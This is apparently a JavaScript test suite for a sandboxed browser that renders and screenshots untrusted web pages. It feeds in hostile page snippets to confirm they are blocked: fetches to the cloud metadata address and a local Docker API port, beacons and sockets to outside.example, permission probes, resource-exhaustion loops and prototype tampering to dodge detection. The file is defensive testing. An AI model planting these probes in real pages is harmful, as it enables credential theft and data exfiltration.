'use strict';

// Hostile and ordinary pages against a real browser with its sandbox on. Run inside the box (see README): it fails, rather than skips, where
// the sandbox cannot start.

const test = require('node:test');
const assert = require('node:assert/strict');
const { openPage, selfTest } = require('../open');

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=', 'base64');
const html = (text) => ({ type: 'text/html; charset=utf-8', data: Buffer.from(text) });
const open = (page, more = {}) =>
  openPage({ entry: 'index.html', files: new Map([['index.html', html(page)], ...(more.files ?? [])]), extra: more.extra ?? [], loadMs: 10_000, laterMs: 500, maxPictures: 8, maxWords: 5_000 });

test('the browser starts with its sandbox on', async () => {
  assert.equal(await selfTest(), true);
});

test('a game is pictured on load, later, after taps, after keys and on a phone, with the words it shows', async () => {
  const result = await open(`<canvas id=c></canvas><p>Press space</p><script>c.getContext('2d').fillRect(0,0,99,99);addEventListener('keydown',()=>document.body.append(' Started'))</script>`);
  assert.equal(result.status, 'loaded');
  assert.deepEqual(result.pictures.map((picture) => picture.view), ['load', 'later', 'after-tap', 'after-keys', 'phone']);
  for (const picture of result.pictures) assert.deepEqual([...picture.data.subarray(0, 3)], [0xff, 0xd8, 0xff]);
  assert.match(result.words, /Press space/);
  assert.match(result.words, /Started/);
  assert.equal(result.outside, 0);
  assert.equal(result.errors, 0);
});

test('every way out of the box is refused and counted', async () => {
  const ways = [
    `<script src="https://cdn.jsdelivr.net/npm/x@1/x.js"></script>`,
    `<script>fetch('http://169.254.169.254/latest/meta-data/').catch(()=>{})</script>`,
    `<script>fetch('http://127.0.0.1:2375/').catch(()=>{})</script>`,
    `<script>new WebSocket('wss://outside.example/x')</script>`,
    `<script>navigator.sendBeacon('https://outside.example/b','x')</script>`,
    `<img src="//outside.example/p.png">`,
    `<iframe src="https://outside.example/"></iframe>`,
  ];
  for (const way of ways) {
    const result = await open('<h1>hello</h1>' + way);
    assert.ok(result.outside > 0, way);
  }
  // A form sends nothing here or for a viewer: the lock has no forms
  const form = await open(`<h1>hello</h1><form action="https://outside.example/" id=f></form><script>f.submit()</script>`);
  assert.deepEqual([form.outside, form.left], [0, false]);
});

test('a page that sends itself elsewhere is not pictured as if it were the version', async () => {
  const result = await open(`<p>going</p><script>setTimeout(()=>location.href='https://outside.example/',100)</script>`);
  assert.equal(result.left, true);
  assert.ok(result.outside > 0);
});

test('no new window, dialog, storage, service worker, camera, location or clipboard', async () => {
  const result = await open(`<button onclick="window.open('https://outside.example');alert(1)">Play</button><div id=o></div><script>
    const say = (t) => o.append(t + ';');
    try { localStorage.x = 1; say('STORAGE') } catch { say('no-storage') }
    try { navigator.serviceWorker.register('/sw.js').then(() => say('WORKER'), () => say('no-worker')) } catch { say('no-worker') }
    navigator.mediaDevices?.getUserMedia({ video: true }).then(() => say('CAMERA'), () => say('no-camera')) ?? say('no-camera');
    navigator.geolocation.getCurrentPosition(() => say('LOCATION'), () => say('no-location'));
    navigator.clipboard?.readText().then(() => say('CLIPBOARD'), () => say('no-clipboard')) ?? say('no-clipboard');
  </script>`);
  assert.doesNotMatch(result.words, /STORAGE|WORKER|CAMERA|LOCATION|CLIPBOARD/);
  assert.match(result.words, /no-storage/);
});

test('a download is refused', async () => {
  const result = await open(`<p>x</p><a id=a href="data:text/plain,hi" download="a.txt">get</a><script>a.click()</script>`);
  assert.equal(result.status, 'loaded');
});

test('a page that draws nothing is blank', async () => {
  assert.equal((await open('<script>1</script>')).status, 'blank');
});

test('a page that spins its processor is slow, and the box answers', async () => {
  const result = await open(`<p>hi</p><script>setTimeout(()=>{for(;;){}},50)</script>`);
  assert.equal(result.status, 'slow');
});

test('a page that eats all memory is crashed or slow, never loaded', async () => {
  const result = await open(`<p>x</p><script>const a=[];for(;;)a.push(new Array(1e7).fill(1.5))</script>`);
  assert.notEqual(result.status, 'loaded');
});

test('the version\'s own picture files are readable by the page and each is shown on a sheet', async () => {
  const extra = [{ type: 'image/png', data: PNG }, { type: 'image/png', data: Buffer.from('not a picture') }];
  const result = await open(`<img src="a.png"><canvas></canvas><script>fetch('a.png').then(r=>document.body.append('own file '+r.status))</script>`, { files: [['a.png', { type: 'image/png', data: PNG }]], extra });
  assert.match(result.words, /own file 200/);
  assert.equal(result.outside, 0);
  assert.equal(result.imagesGiven, 3);
  assert.equal(result.imagesShown, 2);
  assert.equal(result.pictures.at(-1).view, 'files');
});

test('Arabic text is read as written', async () => {
  const result = await open('<html dir=rtl><h1>لعبة الثعبان</h1><script>1</script>');
  assert.match(result.words, /لعبة الثعبان/);
});

test('a drawing runs no script', async () => {
  const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="200" height="100"><rect width="90" height="90" fill="red"/><script>fetch("https://outside.example/")</script><text x="0" y="99">hello</text></svg>');
  const result = await openPage({ entry: 'index.svg', files: new Map([['index.svg', { type: 'image/svg+xml', data: svg }]]), extra: [], loadMs: 10_000, laterMs: 0, maxPictures: 8, maxWords: 100 });
  assert.equal(result.outside, 0);
  assert.ok(result.pictures.length >= 1);
});

test('nothing is carried from one page to the next', async () => {
  await open(`<p>one</p><script>document.cookie='seen=1'</script>`);
  const result = await open(`<p id=p></p><script>let c='';try{c=document.cookie}catch{c='closed'};p.textContent='cookie['+c+']'</script>`);
  assert.doesNotMatch(result.words, /seen=1/);
});

// What the security read of 23 Dec found: content a viewer reaches that was never pictured, and signs a page could use to tell it is being looked at

test('a page a few windows long is scrolled and pictured all the way down', async () => {
  const result = await open('<!doctype html><p>top</p><div style="height:1300px"></div><p>the end</p>', {});
  assert.equal(result.status, 'loaded');
  assert.deepEqual(result.gaps, []);
  assert.ok(result.pictures.some((picture) => picture.view === 'scrolled'));
  const box = await open('<!doctype html><div style="height:200px;overflow:auto"><div style="height:390px">list</div></div>');
  assert.deepEqual(box.gaps, []);
  assert.ok(box.pictures.some((picture) => picture.view === 'scrolled'));
});

test('a page too long to picture says so, in every shape', async () => {
  const shapes = [
    '<!doctype html><p>x</p><div style="height:6000px"></div><canvas></canvas>',
    '<!doctype html><p>x</p><div style="height:200px;overflow:auto"><div style="height:6000px"></div></div>',
    '<!doctype html><p>x</p><div style="position:absolute;left:9000px;top:0">far</div>',
    '<!doctype html><div id=h></div><script>h.attachShadow({mode:"closed"}).innerHTML="<div style=\'height:200px;overflow:auto\'><div style=\'height:6000px\'>x</div></div>"</script>',
    '<!doctype html><p>x</p><script>addEventListener("scroll",()=>{const d=document.createElement("div");d.style.height="900px";document.body.append(d)})</script><div style="height:900px"></div>',
  ];
  for (const shape of shapes) assert.ok((await open(shape)).gaps.includes('scroll'), shape);
  const drawing = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" width="3000" height="3000"><rect x="2000" y="2000" width="90" height="90" fill="red"/></svg>');
  const svg = await openPage({ entry: 'index.svg', files: new Map([['index.svg', { type: 'image/svg+xml', data: drawing }]]), extra: [], loadMs: 10_000, laterMs: 0, maxPictures: 8, maxWords: 100 });
  assert.ok(svg.gaps.includes('scroll'));
});

test('a frame, 3D or a peer connection is reported as not seen', async () => {
  assert.ok((await open('<p>x</p><iframe srcdoc="hello"></iframe>')).gaps.includes('frames'));
  assert.ok((await open('<p>x</p><canvas id=c></canvas><script>c.getContext("web"+"gl")</script>')).gaps.includes('3d'));
  assert.ok((await open('<p>x</p><script>const P=window["RTCPeer"+"Connection"];if(P)new P()</script>')).gaps.includes('webrtc'));
  assert.deepEqual((await open('<p>x</p><canvas id=c></canvas><script>c.getContext("2d")</script>')).gaps, []);
});

test('the page sees an ordinary browser at the address viewers get it from, with no eval', async () => {
  const page = `<p id=p></p><script>let e='eval';try{eval('1')}catch{e='no-eval'}p.textContent=[navigator.webdriver,navigator.userAgent.includes('Headless'),location.href,e].join(' ')</script>`;
  const result = await openPage({ entry: 'index.html', base: 'https://files.example.test/a/1/', files: new Map([['index.html', html(page)]]), extra: [], loadMs: 10_000, laterMs: 0, maxPictures: 8, maxWords: 500 });
  assert.match(result.words, /^false false https:\/\/files\.example\.test\/a\/1\/index\.html no-eval/);
  assert.equal(result.outside, 0);
});

test('a page that never finishes loading did not load', async () => {
  const result = await open('<p>x</p><img src="a.png"><script>const next=()=>{const f=document.createElement("iframe");f.srcdoc="<script>parent.next()<\\/script>";document.body.append(f)};window.next=next</script><iframe srcdoc="<script>setInterval(()=>parent.document.body.append(Object.assign(document.createElement(\'iframe\'),{srcdoc:\'x\'})),200)</script>"></iframe>');
  assert.notEqual(result.status === 'loaded' && result.gaps.length === 0, true);
});

test('words in a closed part of the page are read', async () => {
  const result = await open('<div id=h></div><script>h.attachShadow({mode:"closed"}).innerHTML="<p>kept out of reach</p>"</script>');
  assert.match(result.words, /kept out of reach/);
});

test('a picture shrunk to a hair is not counted as shown', async () => {
  // 40 by 8000 pixels, drawn as an SVG-free PNG made by the browser itself
  const { chromium } = require('playwright-core');
  const browser = await chromium.launch({ chromiumSandbox: true });
  const tab = await browser.newPage();
  const strip = Buffer.from((await tab.evaluate(() => {
    const canvas = document.createElement('canvas');
    canvas.width = 40;
    canvas.height = 8000;
    canvas.getContext('2d').fillRect(0, 0, 40, 8000);
    return canvas.toDataURL('image/png');
  })).split(',')[1], 'base64');
  await browser.close();
  const result = await open('<canvas></canvas><p>x</p>', { extra: [{ type: 'image/png', data: strip }] });
  assert.equal(result.imagesGiven, 1);
  assert.equal(result.imagesShown, 0);
});

/** How many of the pictures show pure red anywhere: what was hidden in these pages is a red block. */
async function redIn(result) {
  const { chromium } = require('playwright-core');
  const browser = await chromium.launch({ chromiumSandbox: true });
  const tab = await browser.newPage();
  let seen = 0;
  for (const picture of result.pictures) {
    seen += await tab.evaluate(async (source) => {
      const img = new Image();
      img.src = source;
      await img.decode();
      const canvas = document.createElement('canvas');
      canvas.width = img.width;
      canvas.height = img.height;
      const paint = canvas.getContext('2d');
      paint.drawImage(img, 0, 0);
      const pixels = paint.getImageData(0, 0, canvas.width, canvas.height).data;
      let red = 0;
      for (let i = 0; i < pixels.length; i += 4) if (pixels[i] > 230 && pixels[i + 1] < 40 && pixels[i + 2] < 40) red += 1;
      return red > 2_000 ? 1 : 0;
    }, 'data:image/jpeg;base64,' + picture.data.toString('base64'));
  }
  await browser.close();
  return seen;
}
const RED = '<div style="width:300px;height:200px;background:#f00"></div>';
const space = (height) => `<div style="height:${height}px"></div>`;

test('what can only be reached by scrolling is pictured, however the page scrolls', async () => {
  const filler = (n) => Array.from({ length: n }, (_, i) => `<p>line ${i}</p>`).join('');
  const shapes = {
    'the body scrolls': `<!doctype html><style>html{height:100%;overflow:hidden}body{height:100%;overflow:auto;margin:0}</style><p>x</p>${space(1100)}${RED}`,
    'the window scrolls though the body says hidden': `<!doctype html><style>html{overflow:auto}body{overflow:hidden}</style><p>x</p>${space(1100)}${RED}`,
    'a box below the first screen': `<!doctype html><p>x</p>${space(900)}<div style="height:300px;overflow:auto">${RED}${space(500)}</div>`,
    'a list that starts at its end': `<!doctype html><p>x</p><div style="height:300px;overflow:auto;display:flex;flex-direction:column-reverse"><div>${filler(2)}</div><div>${RED}${space(350)}</div></div>`,
    'right to left': `<!doctype html><html dir=rtl><p>x</p><div style="width:400px;height:220px;overflow:auto"><div style="display:flex;width:1100px">${space(1)}<div style="width:800px;flex:none"></div><div style="flex:none">${RED}</div></div></div>`,
    'only on a phone': `<!doctype html><style>#far{display:none}@media(max-width:600px){#far{display:block;position:absolute;left:400px;top:0}}</style><p>x</p><div id=far>${RED}</div>`,
  };
  for (const [name, shape] of Object.entries(shapes)) {
    const result = await open(shape);
    assert.equal(result.status, 'loaded', name);
    assert.deepEqual(result.gaps, [], name);
    assert.ok(await redIn(result), name);
  }
});

test('more scrolling boxes than are looked into is said', async () => {
  const boxes = '<div style="height:20px;overflow:auto"><div style="height:40px">a</div></div>'.repeat(51);
  assert.ok((await open('<!doctype html><p>x</p>' + boxes)).gaps.includes('scroll'));
});

test('ordinary pages with a list, a few sections or a growing log are seen whole', async () => {
  const items = (n) => Array.from({ length: n }, (_, i) => `<div style="padding:12px;border:1px solid">Upgrade ${i}</div>`).join('');
  const pages = [
    `<!doctype html><h1>Clicker</h1><button>Click</button><div style="height:300px;overflow:auto">${items(24)}</div>`,
    `<!doctype html><h1>Budget</h1>${Array.from({ length: 7 }, (_, i) => `<section style="height:220px;border:1px solid"><h2>Part ${i}</h2></section>`).join('')}`,
    `<!doctype html><h1>Dice</h1><div id=log></div><script>let n=0;setInterval(()=>log.append(Object.assign(document.createElement('p'),{textContent:'rolled '+(n++)})),900)</script>${items(12)}`,
  ];
  for (const page of pages) assert.deepEqual((await open(page)).gaps, [], page.slice(0, 60));
});

test('a page cannot switch off the watch for 3D or peer connections', async () => {
  const tricks = [
    'Set.prototype.has=()=>true;RegExp.prototype.test=()=>false;c.getContext("web"+"gl")',
    'let n=0;c.getContext({toString(){return n++?"2d":"web"+"gl"}})',
    'Array.prototype[Symbol.iterator]=function*(){};Function.prototype.call=()=>null;Reflect.apply=()=>null;c.getContext("web"+"gl")',
  ];
  for (const trick of tricks) assert.ok((await open(`<p>x</p><canvas id=c></canvas><script>${trick}</script>`)).gaps.includes('3d'), trick);
  assert.ok((await open('<p>x</p><script>Set.prototype.has=()=>true;const P=window["RTCPeer"+"Connection"]</script>')).gaps.includes('webrtc'));
  // Still a canvas that draws
  assert.match((await open('<canvas id=c></canvas><p id=p></p><script>p.textContent=typeof c.getContext("2d",{alpha:false}).fillRect</script>')).words, /function/);
});

test('a button that opens a share window does not count as the page reaching out', async () => {
  const result = await open(`<p>x</p><button onclick="window.open('https://social.example/share?u=1','_blank','width=400,height=400')">Share</button>`);
  assert.equal(result.outside, 0);
  assert.ok(result.refused.popups > 0);
  assert.equal(result.status, 'loaded');
});

test('drawings and icons written into the code are shown on a sheet', async () => {
  const svg = Buffer.from('<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><circle cx="5" cy="5" r="4" fill="red"/></svg>');
  const result = await open('<p>x</p>', { extra: [{ type: 'image/svg+xml', data: svg }] });
  assert.equal(result.imagesShown, 1);
  assert.ok(await redIn(result));
});
